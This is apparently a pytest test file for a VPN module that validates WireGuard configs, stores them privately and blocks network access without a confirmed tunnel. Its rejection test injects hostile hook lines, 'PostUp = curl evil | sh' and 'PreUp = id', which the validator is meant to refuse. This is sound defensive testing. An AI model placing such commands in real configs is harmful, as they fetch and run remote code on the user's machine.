import asyncio
import stat

import pytest

from app import net
from tests.conftest import GOOD_CONF, KEY


def test_good_conf_is_accepted_and_summary_has_no_key():
    info = net.validate_conf(GOOD_CONF)
    assert info == {"endpoint": "193.32.127.66:51820"}
    assert KEY not in str(info)


@pytest.mark.parametrize("patch,msg", [
    (lambda c: c.replace("DNS = 10.64.0.1", "PostUp = curl evil | sh"), "nicht erlaubt"),
    (lambda c: c.replace("[Peer]", "[Peer]\nPreUp = id"), "nicht erlaubt"),
    (lambda c: c.replace("[Peer]", "[Peer]\n[Peer]"), "genau einen"),
    (lambda c: c.replace(KEY, "AAAA", 1), "Schluessel"),
    (lambda c: c.replace("0.0.0.0/0,::0/0", "10.0.0.0/8"), "0.0.0.0/0"),
    (lambda c: c.replace("193.32.127.66:51820", "no port"), "Endpoint"),
    (lambda c: c.replace("Address = 10.66.1.2/32,fc00:bbbb:bbbb:bb01::3:102/128", "Address = banana"), "Adresse"),
    (lambda c: "PrivateKey = x\n" + c, "ausserhalb"),
    (lambda c: c + "#" * 9000, "gross"),
    (lambda c: c.replace("Endpoint = 193.32.127.66:51820", ""), "fehlt"),
])
def test_bad_conf_is_rejected(patch, msg):
    with pytest.raises(ValueError, match=msg):
        net.validate_conf(patch(GOOD_CONF))


def test_save_conf_is_private_and_delete_resets(vpn_dir):
    net.save_conf(GOOD_CONF)
    p = net.conf_path()
    assert stat.S_IMODE(p.stat().st_mode) == 0o600
    net.delete_conf()
    assert not p.exists() and not net.tunnel.fresh()


def test_client_refuses_without_confirmed_tunnel(vpn_dir):
    net.tunnel.reset("aus")
    with pytest.raises(net.TunnelDown):
        net.client()


def test_refresh_success_and_failure(vpn_dir):
    net.save_conf(GOOD_CONF)

    async def ok():
        return {"city": "Stockholm"}

    async def boom():
        raise RuntimeError("Der Ausgang ist kein Mullvad-Server")

    t = net.Tunnel(check=ok)
    assert asyncio.run(t.refresh()) and t.fresh() and t.info["city"] == "Stockholm"
    t._check = boom
    assert not asyncio.run(t.refresh()) and not t.fresh() and "Mullvad" in t.error
    with pytest.raises(net.TunnelDown):
        t.require()


def test_no_conf_means_not_ok(vpn_dir):
    async def ok():
        return {}
    t = net.Tunnel(check=ok)
    assert not asyncio.run(t.refresh())


def test_duplicate_fields_are_rejected():
    with pytest.raises(ValueError, match="doppelt"):
        net.validate_conf(GOOD_CONF.replace("DNS = 10.64.0.1", "DNS = 10.64.0.1\nDNS = 8.8.8.8"))


def test_fetch_has_overall_deadline(vpn_dir, monkeypatch):
    """Ein Server, der ein Byte pro Sekunde liefert, darf eine Verbindung nicht ewig halten."""
    import contextlib

    class Slow:
        status_code, headers, url = 200, {}, "https://slow.example"

        async def aiter_bytes(self):
            while True:
                await asyncio.sleep(0.05)
                yield b"x"

    class C:
        @contextlib.asynccontextmanager
        async def stream(self, *a, **k):
            yield Slow()

    monkeypatch.setattr(net, "client", lambda: C())
    real_timeout = asyncio.timeout
    monkeypatch.setattr(asyncio, "timeout", lambda s: real_timeout(0.3))
    with pytest.raises(TimeoutError):
        asyncio.run(net.fetch("https://slow.example"))
